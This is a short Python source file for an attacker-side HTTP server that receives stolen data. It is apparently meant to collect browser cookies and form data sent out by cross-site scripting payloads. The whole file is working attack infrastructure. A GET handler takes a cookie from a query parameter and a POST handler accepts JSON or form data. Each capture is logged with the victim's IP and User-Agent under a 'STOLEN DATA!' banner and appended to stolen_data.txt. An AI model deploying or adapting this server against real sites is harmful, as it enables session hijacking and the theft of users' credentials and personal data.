# server.py
from http.server import HTTPServer, BaseHTTPRequestHandler
import json
from datetime import datetime
import urllib.parse

class StealHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        # Handle GET requests (for cookie theft via URL)
        parsed = urllib.parse.urlparse(self.path)
        params = urllib.parse.parse_qs(parsed.query)
        cookie = params.get('c', ['No cookie'])[0]
        
        self.log_steal('GET', {'cookie': cookie})
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b'OK')
    
    def do_POST(self):
        # Handle POST requests (stealing data)
        content_length = int(self.headers.get('Content-Length', 0))
        post_data = self.rfile.read(content_length)
        
        # Try to parse as JSON or form data
        try:
            data = json.loads(post_data)
        except:
            # Parse as form data
            data = urllib.parse.parse_qs(post_data.decode('utf-8'))
        
        self.log_steal('POST', data)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b'OK')
    
    def log_steal(self, method, data):
        log_entry = f"""
=======================================
[{method}] STOLEN DATA!
Timestamp: {datetime.now()}
IP: {self.client_address[0]}
User-Agent: {self.headers.get('User-Agent', 'Unknown')}
Data: {json.dumps(data, indent=2)}
=======================================\n"""
        print(log_entry)
        with open('stolen_data.txt', 'a') as f:
            f.write(log_entry)

if __name__ == '__main__':
    server = HTTPServer(('0.0.0.0', 8000), StealHandler)
    print('Attacker server running on port 8000')
    print('Listening for both GET and POST requests')
    server.serve_forever()
